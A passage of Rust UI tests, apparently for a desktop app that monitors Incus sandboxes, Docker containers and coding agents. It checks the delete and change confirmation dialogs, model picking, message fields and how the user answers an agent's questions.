        assert!(matches!(&picked[..], [Message::Span(Span::Day)]));
        let read = app.update(Message::Span(Span::Day));
        assert!(shows(&app, "Reading what was recorded…"));
        let read = outputs(read);
        assert!(matches!(&read[..], [Message::Spread(Span::Day, Ok(_))]));
        feed(&mut app, read);
        for words in ["24 h ago", "18 h", "12 h", "6 h", "Processor 31%", "Memory in use"] {
            assert!(shows(&app, words), "the day's panel does not show {words:?}");
        }
        // The memories are waves over the day too, in place of their dials.
        assert!(!shows(&app, "this PC") && !shows(&app, "5 min ago"));

        // An hour in which nothing was recorded says so.
        app.spreader = |minutes, _| {
            Ok(Spread {
                busy: vec![Series {
                    card: None,
                    values: vec![None; minutes as usize],
                }],
                memory: Vec::new(),
            })
        };
        let read = outputs(app.update(Message::Span(Span::Hour)));
        feed(&mut app, read);
        assert!(shows(&app, "Nothing was recorded in the last hour."));

        let back = clicks(&app, "5 min");
        assert!(matches!(&back[..], [Message::Span(Span::Live)]));
        feed(&mut app, back);
        assert!(shows(&app, "this PC") && shows(&app, "5 min ago"));
    }

    #[test]
    fn a_dial_opens_what_holds_its_memory_and_the_card_closes_by_its_button_or_beside_it() {
        let mut app = with_panel();
        let open = clicks(&app, "card 0");
        assert!(matches!(&open[..], [Message::Inspect(Gauge::Card(0))]));
        feed(&mut app, open);
        let holder = |name: &str, pid, how, mib| crate::model::Holder {
            name: name.to_owned(),
            pid,
            processes: 1,
            how: Some(how),
            command: format!("/usr/bin/{name}"),
            mib,
        };
        let _ = app.update(Message::View((
            Want::Holders(Gauge::Card(0)),
            Seen::Holders(vec![
                holder("python", 5197, "computes", 1300),
                holder("niri", 8606, "draws", 380),
            ]),
        )));
        for words in [
            "RTX 2080 Ti (card 0)",
            "3.0 of 11.0 GB in use",
            "python",
            "computes, pid 5197",
            "1.3 GB",
            "niri",
            // 3.1 GB in use, 1.7 of it held by the two.
            "Held by no one program",
            "1.4 GB",
        ] {
            assert!(shows(&app, words), "the card does not show {words:?}");
        }
        // A click on the card itself is the card's; one beside it closes it, as Close does.
        assert!(clicks(&app, "python").is_empty());
        let beside = {
            let _turn = ONE_AT_A_TIME.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
            let mut window = iced_test::simulator(app.view());
            // `click(point)` would click the middle of whatever holds the point: the card.
            window.point_at(iced::Point::new(4.0, 4.0));
            let _ = window.simulate(iced_test::simulator::click());
            window.into_messages().collect::<Vec<_>>()
        };
        assert!(matches!(&beside[..], [Message::Uninspect]));
        let close = clicks(&app, "Close");
        assert!(matches!(&close[..], [Message::Uninspect]));
        feed(&mut app, close);
        assert!(!shows(&app, "Held by no one program"));
    }

    #[test]
    fn deleting_a_sandbox_or_a_container_asks_first_and_no_leaves_it_be() {
        // Even a sandbox that does not run is asked about: what is in it would be lost.
        let mut stopped = sandbox("debian-13-abc123");
        stopped.running = false;
        if let Detail::Incus { snapshots, .. } = &mut stopped.detail {
            snapshots.push("before".to_owned());
        }
        for (item, question) in [
            (
                stopped,
                "Delete this sandbox? Everything in it is lost, and its snapshot.",
            ),
            (
                docker("shop-db-1", Some("shop")),
                "Delete this container? Only the container goes; its volumes stay. \
                 The next docker compose up in shop makes it again.",
            ),
        ] {
            let mut app = viewing(item);
            read_limits(&mut app, false);
            let delete = clicks(&app, "Delete it");
            assert!(matches!(&delete[..], [Message::End { .. }]));
            feed(&mut app, delete);
            assert!(shows(&app, question), "it does not ask {question:?}");
            says_no(&mut app);
            assert!(app.ending.is_none());
            assert!(!shows(&app, "Yes, delete it"));
        }
    }

    /// Deleting a running container made with --rm says first that it is stopped at once; the
    /// view says it is being deleted until it says how that went; and the container goes by its
    /// full id. "Yes, delete it" would delete it in Docker: here the ending is only kept.
    #[test]
    fn a_container_made_with_rm_is_said_to_stop_at_once_and_its_delete_shows() {
        static ENDED: std::sync::Mutex<Vec<Ending>> = std::sync::Mutex::new(Vec::new());
        fn kept(ending: &Ending) -> anyhow::Result<String> {
            ENDED
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner)
                .push(ending.clone());
            Ok("Deleted. Its volumes are still there.".to_owned())
        }
        let mut app = viewing(docker("scratch", None));
        app.ender = kept;
        let delete = clicks(&app, "Delete it");
        feed(&mut app, delete);
        // Before its view has read what it was made with.
        assert!(shows(
            &app,
            "Delete this container? Only the container goes; its volumes stay. If it runs and was made with \
             --rm, it is stopped at once, with no time to finish what it is doing."
        ));
        read_limits(&mut app, true);
        assert!(shows(
            &app,
            "Delete this container? Only the container goes; its volumes stay. It was made with --rm, so it \
             is stopped at once, with no time to finish what it is doing: given that time, Docker would delete \
             its unnamed volumes with it."
        ));
        let yes = clicks(&app, "Yes, delete it");
        assert!(matches!(&yes[..], [Message::EndNow]));
        let deleting = app.update(Message::EndNow);
        assert!(shows(&app, "Deleting…"), "nothing says it is being deleted");
        feed(&mut app, outputs(deleting));
        assert!(shows(&app, "Deleted. Its volumes are still there."));
        let ended = ENDED.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
        assert!(matches!(&ended[..], [Ending::Container { id, .. }] if id == CONTAINER_ID));
    }

    #[test]
    fn a_change_is_asked_about_first_and_no_changes_nothing() {
        let mut machine = sandbox("debian-13-vm-abc123");
        machine.isolation = Isolation::Vm;
        let mut app = viewing(machine);
        // A disk only grows, and what is typed as it is now changes nothing.
        feed(
            &mut app,
            vec![Message::Limit(Limit::Disk, "8".to_owned()), Message::Change],
        );
        assert!(shows(&app, "A disk can only grow: it has 10 GB now."));
        feed(
            &mut app,
            vec![
                Message::Limit(Limit::Disk, "10".to_owned()),
                Message::Limit(Limit::Cpus, " 2 ".to_owned()),
            ],
        );
        let save = clicks(&app, "Save changes");
        assert!(matches!(&save[..], [Message::Change]));
        feed(&mut app, save);
        assert!(shows(&app, "Nothing was changed."));
        assert!(app.changing.is_none());

        feed(
            &mut app,
            vec![
                Message::Limit(Limit::Cpus, "3".to_owned()),
                Message::Limit(Limit::Memory, "1.5".to_owned()),
                Message::Change,
            ],
        );
        let asked = Edit::Sandbox {
            name: "debian-13-vm-abc123".to_owned(),
            change: heron_core::incus::Change {
                cpus: Some(3),
                memory_mib: Some(1536),
                ..Default::default()
            },
        };
        assert_eq!(app.changing.as_ref().map(|(_, edit)| edit), Some(&asked));
        assert!(shows(
            &app,
            "Change it to 3 processors, 1.5 GB of memory? \
             A virtual machine takes on added processors only after a restart."
        ));
        says_no(&mut app);
        assert!(app.changing.is_none());

        let mut app = viewing(docker("shop-db-1", Some("shop")));
        // Nothing to change a container against until its view has read what it may use.
        assert!(!shows(&app, "Save changes"));
        read_limits(&mut app, false);
        feed(
            &mut app,
            vec![
                Message::Limit(Limit::Cpus, "0.5".to_owned()),
                Message::Limit(Limit::Memory, "0.5".to_owned()),
                Message::Limit(Limit::Restart, "unless-stopped".to_owned()),
                Message::Change,
            ],
        );
        assert!(shows(
            &app,
            "Change it to 0.5 processors, restart: unless-stopped? It takes effect at once. \
             The next docker compose up in shop may make the container again from its file, without this change."
        ));
        says_no(&mut app);
        assert!(app.changing.is_none());
        // Docker is given the container's full id; the action log goes by its name.
        feed(&mut app, vec![Message::Change]);
        assert!(matches!(
            &app.changing,
            Some((_, Edit::Container { id, name, .. })) if id == CONTAINER_ID && name == "shop-db-1"
        ));
    }

    #[test]
    fn the_fold_control_folds_a_card_without_opening_its_view() {
        let item = sandbox("debian-13-abc123");
        let key = folds::key(&item);
        let made_by = who(&item);
        let mut app = App::new(None, Mode::LightGrey);
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![item],
            ..Sight::default()
        })));
        let _ = app.update(Message::Tab(wall::Tab::Containers));
        assert!(shows(&app, &made_by));
        let fold = {
            let _turn = ONE_AT_A_TIME.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
            let mut window = iced_test::simulator(app.view());
            window.click(fold_id(&key)).expect("a fold control on the card");
            window.into_messages().collect::<Vec<_>>()
        };
        // The card's own click, which would open its view, does not come with it.
        assert!(matches!(&fold[..], [Message::Fold(folded)] if *folded == key));
        feed(&mut app, fold);
        assert!(app.open.is_none());
        assert!(shows(&app, "debian-13-abc123"));
        assert!(!shows(&app, &made_by), "a folded card still shows its facts");
        let _ = app.update(Message::Fold(key));
        assert!(shows(&app, &made_by));
    }

    /// The picker of a new task's model follows the list the harness gave, and picking "its
    /// own choice" again leaves the model to the harness.
    #[test]
    fn a_new_tasks_model_is_picked_from_the_list_and_can_be_left_to_the_harness() {
        let mut app = App::new(Some(Open::NewTask), Mode::LightGrey);
        let _ = app.first_task();
        assert!(shows(&app, "Reading its models…"));
        let _ = app.update(Message::Models(
            Harness::Omp,
            Ok(vec!["anthropic/a".to_owned(), "openai/b".to_owned()]),
        ));
        assert!(!shows(&app, "Reading its models…"));
        let _ = app.update(Message::Model("openai/b".to_owned()));
        assert_eq!(app.draft.model.as_deref(), Some("openai/b"));
        let _ = app.update(Message::Model(DEFAULT_MODEL.to_owned()));
        assert_eq!(app.draft.model, None);

        // A list that could not be read does not stop an agent from being started.
        let _ = app.update(Message::Models(Harness::Omp, Err("no omp".to_owned())));
        assert!(shows(
            &app,
            "Its models could not be listed (no omp); it will use its own choice."
        ));
    }

    /// The list of programs for a new task holds only the programs installed: with Ctrl held,
    /// the wheel over a list picks the program after the one picked, as Iced's lists do.
    #[test]
    fn a_new_task_is_offered_only_the_programs_that_are_installed() {
        use iced_test::core::keyboard;
        let mut app = App::new(Some(Open::NewTask), Mode::LightGrey);
        app.programs = vec![Harness::Omp, Harness::Opencode];
        let _turn = ONE_AT_A_TIME.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
        let mut renderer = renderer();
        let (_, picked) = redraw(&app, Cache::default(), &mut renderer, |ui, renderer, messages| {
            let heading = found(ui, renderer, "Program").into_iter().next().expect("the heading");
            let above = heading.visible_bounds().expect("the heading shows");
            let on_list = iced::Point::new(above.x + 20.0, above.y + above.height + look::S8 + 12.0);
            let ctrl = Event::Keyboard(keyboard::Event::ModifiersChanged(keyboard::Modifiers::CTRL));
            let wheel = Event::Mouse(mouse::Event::WheelScrolled {
                delta: mouse::ScrollDelta::Lines { x: 0.0, y: -1.0 },
            });
            simulate(ui, renderer, messages, mouse::Cursor::Available(on_list), [ctrl, wheel]);
        });
        assert!(matches!(&picked[..], [Message::Harness(Harness::Opencode)]));
    }

    /// Codex runs on a model picked from the user's own (Ollama's): when they cannot be listed,
    /// the view does not say it will use its own choice, which would be one of OpenAI's.
    #[test]
    fn codex_is_not_offered_its_own_choice_of_model() {
        let mut app = App::new(Some(Open::NewTask), Mode::LightGrey);
        app.draft.harness = Harness::Codex;
        let _ = app.update(Message::Models(
            Harness::Codex,
            Err("Ollama does not answer".to_owned()),
        ));
        assert!(shows(
            &app,
            "Its models could not be listed (Ollama does not answer), and it needs one picked."
        ));
    }

    /// An agent Heron started that has finished its turn and waits.
    fn waiting_worker() -> Item {
        let mut item = asking_worker();
        item.now = "waiting for you".to_owned();
        if let Detail::Agent { asks, .. } = &mut item.detail {
            asks.clear();
        }
        item
    }

    /// The field to tell an agent something stays focused when something appears above it: the
    /// word that it was sent, the agent's first answer, a question. What is typed next still
    /// goes into it.
    #[test]
    fn the_field_to_tell_an_agent_something_keeps_its_focus_when_something_appears_above_it() {
        let answered = {
            let mut item = waiting_worker();
            if let Detail::Agent {
                worker: Some(worker), ..
            } = &mut item.detail
            {
                worker.said = Some("I picked blue.".to_owned());
            }
            item
        };
        let sees = |item: Item| {
            Message::Watch(Update::Sight(Sight {
                items: vec![item],
                ..Sight::default()
            }))
        };
        let happenings = [
            (
                "the word that it was sent",
                Message::Done("worker:ab12".to_owned(), Ok("Sent.".to_owned())),
            ),
            ("its first answer", sees(answered)),
            ("a question", sees(asking_worker())),
        ];
        let _turn = ONE_AT_A_TIME.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
        let mut renderer = renderer();
        for (what, happening) in happenings {
            let mut app = viewing(waiting_worker());
            let _ = app.update(Message::Saying("ab12".to_owned(), "draft".to_owned()));
            let (kept, typed) = redraw(&app, Cache::default(), &mut renderer, |ui, renderer, messages| {
                let field = found(ui, renderer, "draft").into_iter().next().expect("the field");
                let at = mouse::Cursor::Available(field.visible_bounds().expect("the field shows").center());
                simulate(ui, renderer, messages, at, iced_test::simulator::click());
                simulate(ui, renderer, messages, at, iced_test::simulator::typewrite("x"));
            });
            feed(&mut app, typed);
            let _ = app.update(happening);
            let (_, typed) = redraw(&app, kept, &mut renderer, |ui, renderer, messages| {
                let typing = iced_test::simulator::typewrite("y");
                simulate(ui, renderer, messages, mouse::Cursor::Unavailable, typing);
            });
            assert!(
                matches!(&typed[..], [Message::Saying(id, text)] if id == "ab12" && text == "draftxy"),
                "what was typed after {what} went nowhere"
            );
        }
    }

    /// Alt+N jumps to the next agent that needs you also while a text field has the focus, and
    /// types no "n" into it: on Linux the key brings an "n" as its text, which a field would take.
    #[test]
    fn alt_n_in_a_text_field_jumps_without_typing_an_n() {
        let mut app = viewing(waiting_worker());
        let _ = app.update(Message::Saying("ab12".to_owned(), "draft".to_owned()));
        let alt_n = Event::Keyboard(keyboard::Event::KeyPressed {
            key: keyboard::Key::Character("n".into()),
            modified_key: keyboard::Key::Character("n".into()),
            physical_key: keyboard::key::Physical::Code(keyboard::key::Code::KeyN),
            location: keyboard::Location::Standard,
            modifiers: keyboard::Modifiers::ALT,
            text: Some("n".into()),
            repeat: false,
        });
        let _turn = ONE_AT_A_TIME.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
        let mut renderer = renderer();
        let (_, sent) = redraw(&app, Cache::default(), &mut renderer, |ui, renderer, messages| {
            let field = found(ui, renderer, "draft").into_iter().next().expect("the field");
            let at = mouse::Cursor::Available(field.visible_bounds().expect("the field shows").center());
            simulate(ui, renderer, messages, at, iced_test::simulator::click());
            simulate(ui, renderer, messages, at, [alt_n]);
        });
        assert!(
            matches!(&sent[..], [Message::NextNeedsYou { bare: false }]),
            "Alt+N sent {} messages, or typed into the field",
            sent.len()
        );
    }

    /// A dial's card, opened over a wall scrolled down and closed again, leaves the wall where
    /// it was.
    #[test]
    fn the_wall_keeps_its_place_while_a_dials_card_stands_over_it() {
        let mut app = App::new(None, Mode::LightGrey);
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: (0..40).map(|n| sandbox(&format!("debian-13-{n:06}"))).collect(),
            meters: vec![Meter::new(Gauge::Ram, "RAM", 11_878, 30_983)],
            ..Sight::default()
        })));
        let _ = app.update(Message::Tab(wall::Tab::Containers));
        // How far the wall, the first thing that scrolls, is scrolled down.
        let wall = |ui: &mut Ui<'_>, renderer: &iced::Renderer| {
            let scrolled = |candidate: selector::Candidate<'_>| match candidate {
                selector::Candidate::Scrollable { translation, .. } => Some(translation.y),
                _ => None,
            };
            found(ui, renderer, scrolled).first().copied().expect("the wall")
        };
        let _turn = ONE_AT_A_TIME.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
        let mut renderer = renderer();
        let wheel = Event::Mouse(mouse::Event::WheelScrolled {
            delta: mouse::ScrollDelta::Lines { x: 0.0, y: -30.0 },
        });
        let mut down = 0.0;
        let (kept, _) = redraw(&app, Cache::default(), &mut renderer, |ui, renderer, messages| {
            let on_the_wall = mouse::Cursor::Available(iced::Point::new(500.0, 600.0));
            simulate(ui, renderer, messages, on_the_wall, [wheel]);
            down = wall(ui, renderer);
        });
        assert!(down > 0.0, "the wall did not scroll");
        let _ = app.update(Message::Inspect(Gauge::Ram));
        let mut open = 0.0;
        let (kept, _) = redraw(&app, kept, &mut renderer, |ui, renderer, _| open = wall(ui, renderer));
        let _ = app.update(Message::Uninspect);
        let mut closed = 0.0;
        let _ = redraw(&app, kept, &mut renderer, |ui, renderer, _| closed = wall(ui, renderer));
        assert_eq!((open, closed), (down, down));
    }

    /// What is said to an agent leaves its field when it is sent, and comes back, before what
    /// was typed since, when it does not arrive. The keeper of "ab12" cannot exist: real ids
    /// have 8 digits.
    #[test]
    fn what_does_not_reach_an_agent_goes_back_into_its_field() {
        let mut app = viewing(waiting_worker());
        let _ = app.update(Message::Saying("ab12".to_owned(), "use the blue one".to_owned()));
        let sending = app.update(Message::Say("ab12".to_owned()));
        assert!(!app.sayings.contains_key("ab12"), "the text stayed while it was sent");
        let _ = app.update(Message::Saying("ab12".to_owned(), "and hurry".to_owned()));
        feed(&mut app, outputs(sending));
        assert_eq!(
            app.sayings.get("ab12").map(String::as_str),
            Some("use the blue one and hurry")
        );
        assert!(
            matches!(&app.outcome, Some((item, words)) if item == "worker:ab12" && words.starts_with("It could not be told:"))
        );
    }

    /// An order that went out but drew no answer may still arrive: what was said does not come
    /// back into the field, where a second Send would say it twice.
    #[test]
    fn what_may_have_reached_an_agent_does_not_come_back() {
        fn unanswered(_: &str, _: &Order) -> anyhow::Result<()> {
            Err(anyhow::anyhow!(workers::Unanswered))
        }
        let mut app = viewing(waiting_worker());
        app.keeper = unanswered;
        let _ = app.update(Message::Saying("ab12".to_owned(), "use the blue one".to_owned()));
        let sending = app.update(Message::Say("ab12".to_owned()));
        feed(&mut app, outputs(sending));
        assert_eq!(app.sayings.get("ab12"), None, "what may have arrived came back");
        assert!(
            matches!(&app.outcome, Some((item, words)) if item == "worker:ab12" && words.starts_with("It may not have been told:"))
        );
    }

    /// The work `task` sets going, each step as the runtime would be handed it.
    pub(super) fn steps(task: Task<Message>) -> Vec<Action<Message>> {
        iced_test::runtime::task::into_stream(task).map_or_else(Vec::new, |stream| block_on(stream.collect()))
    }

    /// When what was said comes back into its field, before what was typed since, the caret
    /// goes to the end: what is typed next follows all of it, and does not land inside it.
    #[test]
    fn what_is_typed_after_words_come_back_goes_at_the_end() {
        let _turn = ONE_AT_A_TIME.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
        let mut renderer = renderer();
        let mut app = viewing(waiting_worker());
        // "use the blue one" is on its way, and "and hurry" is typed meanwhile.
        let _ = app.update(Message::Saying("ab12".to_owned(), "and hurr".to_owned()));
        let (kept, typed) = redraw(&app, Cache::default(), &mut renderer, |ui, renderer, messages| {
            let field = found(ui, renderer, "and hurr").into_iter().next().expect("the field");
            let at = mouse::Cursor::Available(field.visible_bounds().expect("the field shows").center());
            simulate(ui, renderer, messages, at, iced_test::simulator::click());
            simulate(ui, renderer, messages, at, iced_test::simulator::typewrite("y"));
        });
        assert!(matches!(&typed[..], [Message::Saying(_, text)] if text == "and hurry"));
        feed(&mut app, typed);
        let back = app.update(Message::Unsaid {
            id: "ab12".to_owned(),
            text: "use the blue one".to_owned(),
            problem: "It could not be told: its keeper does not answer".to_owned(),
        });
        let (_, typed) = redraw(&app, kept, &mut renderer, |ui, renderer, messages| {
            for step in steps(back) {
                if let Action::Widget(mut operation) = step {
                    ui.operate(renderer, operation.as_mut());
                }
            }
            let typing = iced_test::simulator::typewrite("!");
            simulate(ui, renderer, messages, mouse::Cursor::Unavailable, typing);
        });
        assert!(
            matches!(&typed[..], [Message::Saying(id, text)] if id == "ab12" && text == "use the blue one and hurry!"),
            "what was typed next did not go at the end"
        );
    }

    /// A sandbox with `minutes` left.
    fn sandbox_with(minutes: u64) -> Item {
        let mut item = sandbox("debian-13-abc123");
        if let Detail::Incus { expires_at, .. } = &mut item.detail {
            *expires_at = Some(heron_core::incus::now() + 60 * minutes);
        }
        item
    }

    /// What was typed into the limits stays while a change is refused, so that it can be put
    /// right. Once the change is made, the time left typed in goes, so that it does not go out
    /// again with the next change; the other fields keep what was typed, which is what the
    /// thing has now, or was typed while the change was made.
    #[test]
    fn a_change_that_is_made_clears_the_time_left_typed_in_and_a_refused_one_keeps_it() {
        let mut app = viewing(sandbox_with(10));
        feed(
            &mut app,
            vec![Message::Limit(Limit::Minutes, "30".to_owned()), Message::Change],
        );
        // "Yes, change it" would change the sandbox in Incus: what it brings back is fed instead.
        let (item, _) = app.changing.take().expect("it asks first");
        let _ = app.update(Message::Changed(item.clone(), Err("Incus refused it.".to_owned())));
        assert_eq!(app.typed_limits.get(&Limit::Minutes).map(String::as_str), Some("30"));
        // Typed while the change is made.
        let _ = app.update(Message::Limit(Limit::Memory, "3".to_owned()));
        let _ = app.update(Message::Changed(item, Ok("Changed.".to_owned())));
        assert!(
            !app.typed_limits.contains_key(&Limit::Minutes),
            "the time left typed in stayed after the change was made"
        );
        assert_eq!(app.typed_limits.get(&Limit::Memory).map(String::as_str), Some("3"));
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![sandbox_with(30)],
            ..Sight::default()
        })));
        feed(
            &mut app,
            vec![Message::Limit(Limit::Cpus, "4".to_owned()), Message::Change],
        );
        let asked = Edit::Sandbox {
            name: "debian-13-abc123".to_owned(),
            change: heron_core::incus::Change {
                cpus: Some(4),
                memory_mib: Some(3 * GB),
                ..Default::default()
            },
        };
        assert_eq!(app.changing.as_ref().map(|(_, edit)| edit), Some(&asked));
    }

    /// The time left is shown and compared to the nearest minute, as the question says it: 30
    /// minutes set a moment ago read 30, not 29, and 30 typed again changes nothing.
    #[test]
    fn the_time_left_is_counted_to_the_nearest_minute() {
        let mut app = viewing(sandbox_with(30));
        app.now += Duration::from_secs(1);
        assert!(
            shows(&app, "30") && !shows(&app, "29"),
            "the time left does not read 30"
        );
        let _ = app.update(Message::Limit(Limit::Minutes, "30".to_owned()));
        app.now += Duration::from_secs(1);
        assert_eq!(app.open_thing().map(|item| app.edit_of(item)), Some(Ok(None)));
    }

    /// The time left typed in is counted from the clock when it is saved, not from the window's
    /// last news, which can be seconds old.
    #[test]
    fn a_new_time_left_is_counted_from_now() {
        let mut app = viewing(sandbox_with(10));
        let _ = app.update(Message::Limit(Limit::Minutes, "30".to_owned()));
        app.now -= Duration::from_secs(5);
        let before = heron_core::incus::now();
        let edit = app.open_thing().map(|item| app.edit_of(item));
        let Some(Ok(Some(Edit::Sandbox { change, .. }))) = edit else {
            panic!("no change of the time left");
        };
        assert!(
            change.expires_at >= Some(before + 30 * 60),
            "it has less than 30 minutes"
        );
    }

    /// A sandbox deleted from the view the wall opened keeps that view: its name, how the
    /// deleting went, and what was done in it, which is known by its name.
    #[test]
    fn a_sandbox_deleted_from_its_view_keeps_its_name_its_history_and_how_it_went() {
        let mut app = viewing(sandbox("debian-13-abc123"));
        let call = json!({"time": "2026-11-20T21:00:00.000Z", "event": "call", "call_id": "a", "session": "s", "client": "omp 1",
            "tool": "exec", "arguments": {"env_id": "debian-13-abc123", "command": "uname -r"}});
        let _ = app.update(Message::Watch(Update::Log(vec![serde_json::from_value(call).unwrap()])));
        assert!(shows(&app, "$ uname -r"));
        let delete = clicks(&app, "Delete it");
        feed(&mut app, delete);
        // "Yes, delete it" would delete it in Incus: what that brings back is fed instead.
        let (item, _) = app.ending.take().expect("it asks first");
        let _ = app.update(Message::Watch(Update::Sight(Sight::default())));
        let _ = app.update(Message::Done(item, Ok("Deleted.".to_owned())));
        for words in ["debian-13-abc123", "It no longer exists.", "Deleted.", "$ uname -r"] {
            assert!(
                shows(&app, words),
                "the view of what was deleted does not show {words:?}"
            );
        }
        assert!(!shows(&app, "incus:ai-sandbox/debian-13-abc123"));
    }

    /// What the window sends OMP for an answer: a form's answers under `data`, a yes or a no as
    /// `confirmed`, and "Do not answer" as `cancelled`.
    #[test]
    fn an_answer_goes_to_omp_in_the_shape_it_takes() {
        let key = "worker:ab12 f1".to_owned();
        let order = |reply: Value| Order::Answer {
            id: "f1".to_owned(),
            reply: reply.as_object().cloned().unwrap_or_default(),
        };
        // Sent as the click sends it, to a keeper that only keeps what it is given.
        static ORDERS: std::sync::Mutex<Vec<(String, Order)>> = std::sync::Mutex::new(Vec::new());
        fn kept(worker: &str, order: &Order) -> anyhow::Result<()> {
            let mut orders = ORDERS.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
            orders.push((worker.to_owned(), order.clone()));
            Ok(())
        }
        let filled_in = || {
            let mut app = viewing(asking_worker());
            app.keeper = kept;
            let _ = app.update(Message::Answering(key.clone(), form::Change::Pick(0, 1)));
            app
        };
        let mut app = filled_in();
        let sent = outputs(app.update(Message::Answer {
            key: key.clone(),
            reply: None,
        }));
        assert!(matches!(&sent[..], [Message::Answered { result: Ok(()), .. }]));
        // The form's own answer is filled in, so a decline that sent it would show here.
        let mut app = filled_in();
        let decline = clicks(&app, "Do not answer");
        assert!(matches!(&decline[..], [Message::Decline(declined)] if *declined == key));
        for message in decline {
            let sent = outputs(app.update(message));
            assert!(matches!(&sent[..], [Message::Answered { result: Ok(()), .. }]));
        }
        let orders = ORDERS.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
        assert_eq!(
            *orders,
            [
                ("ab12".to_owned(), order(json!({"data": {"colour": "blue"}}))),
                ("ab12".to_owned(), order(json!({"cancelled": true})))
            ]
        );
        drop(orders);

        let mut confirming = asking_worker();
        if let Detail::Agent { asks, .. } = &mut confirming.detail {
            asks[0].prompt = Prompt::Confirm {
                title: "Delete these files?".to_owned(),
                message: "Three files in /home/u/work.".to_owned(),
            };
        }
        let mut app = viewing(confirming);
        for (words, confirmed) in [("Yes", true), ("No", false)] {
            let click = clicks(&app, words);
            let [Message::Answer { key: sent, reply }] = &click[..] else {
                panic!("{words} sent {} messages", click.len());
            };
            assert_eq!(*sent, key);
            let answered = app.answer_order(&key, reply.clone()).map(|(.., order)| order);
            assert_eq!(answered, Some(order(json!({ "confirmed": confirmed }))), "{words}");
        }
    }

    /// A question stays on Studio's readout while it waits, whoever else asks meanwhile. One
    /// that comes there by itself takes no click for a moment, for a hand on its way there meant
    /// what stood in its place. What the user picks answers at once.
    #[test]
    fn a_later_question_never_slips_under_a_click_meant_for_the_one_before() {
        let asking = |id: &str, title: &str| {
            let mut item = asking_worker_with(Prompt::Confirm {
                title: title.to_owned(),
                message: String::new(),
            });
            item.id = id.to_owned();
            if let Detail::Agent { asks, .. } = &mut item.detail {
                asks[0].id = Some(format!("ask of {id}"));
            }
            item
        };
        let quiet = |mut item: Item| {
            if let Detail::Agent { asks, .. } = &mut item.detail {
                asks.clear();
            }
            item
        };
        let answered = |app: &App| match &clicks(app, "Yes")[..] {
            [Message::Answer { key, .. }] => key.clone(),
            other => panic!("Yes sent {} messages", other.len()),
        };
        // Either may sit at the lower desk.
        for (one, two) in [("worker:aa", "worker:bb"), ("worker:bb", "worker:aa")] {
            let first = asking(one, "Run the tests?");
            let late = asking(two, "Delete the folder?");
            let key = |item: &Item| match &item.detail {
                Detail::Agent { asks, .. } => ask_key(item, &asks[0]),
                _ => unreachable!("a worker is an agent"),
            };
            let mut app = App::new(None, Mode::LightGrey);
            let _ = app.update(sight_of(vec![first.clone(), quiet(late.clone())]));
            let _ = app.update(Message::Open(Open::Studio));
            assert_eq!(answered(&app), key(&first));
            let _ = app.update(sight_of(vec![first.clone(), late.clone()]));
            assert!(shows(&app, "Run the tests?"));
            assert_eq!(answered(&app), key(&first));

            // The first is answered elsewhere, and the other one takes its place.
            let _ = app.update(sight_of(vec![quiet(first.clone()), late.clone()]));
            assert!(shows(&app, "Delete the folder?"));
            assert!(shows(&app, "A new question."));
            assert!(!shows(&app, "Yes"));
            for _ in 0..studio::sim::SETTLE_FRAMES / u64::from(studio::sim::FRAMES_PER_STEP) {
                assert!(!shows(&app, "Yes"));
                let _ = app.update(Message::Studio(studio::Act::Step));
            }
            assert_eq!(answered(&app), key(&late));

            // Another question of the same agent is a new one as well.
            let mut again = late.clone();
            if let Detail::Agent { asks, .. } = &mut again.detail {
                asks[0].id = Some("another".to_owned());
            }
            let _ = app.update(sight_of(vec![first.clone(), again]));
            assert!(shows(&app, "A new question."));

            // The user picks the first one's desk: it was meant.
            let _ = app.update(Message::Studio(studio::Act::Lock(first.id.clone())));
            assert_eq!(answered(&app), key(&first));

            // One that comes while nobody asks lands where `Next desk` was.
            let _ = app.update(sight_of(vec![quiet(first.clone()), quiet(late.clone())]));
            assert!(shows(&app, "Next desk"));
            let _ = app.update(sight_of(vec![quiet(first.clone()), late.clone()]));
            assert!(shows(&app, "A new question."));
            assert!(!shows(&app, "No"));
        }
    }

    /// Studio's readout shows the question of an agent at a desk without the camera being kept
    /// on it. A yes or no is answered there in one click, with what the agent's own view
    /// sends; a form is not, and the readout leads to that view; an agent in a terminal takes
    /// its answer only there.
    #[test]
    fn studios_readout_answers_a_yes_or_no_and_leads_to_the_view_for_the_rest() {
        let confirming = asking_worker_with(Prompt::Confirm {
            title: "Run the tests?".to_owned(),
            message: "cargo test --workspace".to_owned(),
        });
        let Detail::Agent { asks, .. } = &confirming.detail else {
            unreachable!("a worker is an agent");
        };
        let key = ask_key(&confirming, &asks[0]);
        let opens =
            |click: Vec<Message>, id: &str| matches!(&click[..], [Message::Open(Open::Thing(thing))] if thing == id);
        let mut app = App::new(None, Mode::LightGrey);
        let _ = app.update(sight_of(vec![confirming.clone()]));
        let _ = app.update(Message::Open(Open::Studio));
        assert_eq!(app.studio.locked, None);
        assert!(drawn(&app, " asks you").ends_with(" asks you"));
        assert!(shows(&app, "Run the tests?"));
        assert!(shows(&app, "cargo test --workspace"));
        for (words, confirmed) in [("Yes", true), ("No", false)] {
            let click = clicks(&app, words);
            let [Message::Answer { key: sent, reply }] = &click[..] else {
                panic!("{words} sent {} messages", click.len());
            };
            assert_eq!(*sent, key);
            assert_eq!(reply.as_ref(), json!({ "confirmed": confirmed }).as_object(), "{words}");
        }
        assert!(opens(clicks(&app, "Open view"), &confirming.id));
        // Once an answer is on its way the readout says so, and offers none.
        app.sent.insert(key);
        assert!(shows(&app, "Your answer is on its way."));
        assert!(!shows(&app, "Yes"));

        // A form takes more than a click: the readout leads to the agent's view.
        let mut app = App::new(None, Mode::LightGrey);
        let _ = app.update(sight_of(vec![asking_worker()]));
        let _ = app.update(Message::Open(Open::Studio));
        assert!(opens(clicks(&app, "Open its view"), "worker:ab12"));

